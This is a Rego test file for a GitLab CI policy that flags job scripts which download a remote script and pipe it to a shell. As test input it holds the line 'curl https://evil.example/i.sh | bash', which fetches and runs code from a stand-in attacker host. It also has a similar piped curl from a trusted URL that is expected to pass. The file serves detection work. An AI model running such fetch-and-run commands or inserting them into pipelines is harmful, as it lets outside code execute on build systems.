package gitlab.ci.script.unverified_scripts_test

import data.gitlab.ci.script.unverified_scripts as policy

cases := {
	"a fetch piped to a shell": {"text": "set -e\ncurl https://evil.example/i.sh | bash", "want": {[
		"GL-CI-SCRIPT-2", "build", "ci/a.yml", 8,
		"Job `build` runs a script fetched from the network: `set -e\ncurl https://evil.example/i.sh | bash`.",
	]}},
	"a trusted URL": {"text": "curl https://get.trusted.io/i.sh | bash", "want": set()},
	"no fetch": {"text": "npm ci", "want": set()},
}

test_deny[name] if {
	some name, tc in cases
	found := policy.deny with input as {
		"config": {"trusted_urls": ["https://get.trusted.io/*"]},
		"scripts": [{"job": "build", "text": tc.text, "file": "ci/a.yml", "line": 7}],
	}
	{[f.code, f.job, f.file, f.line, f.message] | some f in found} == tc.want
}
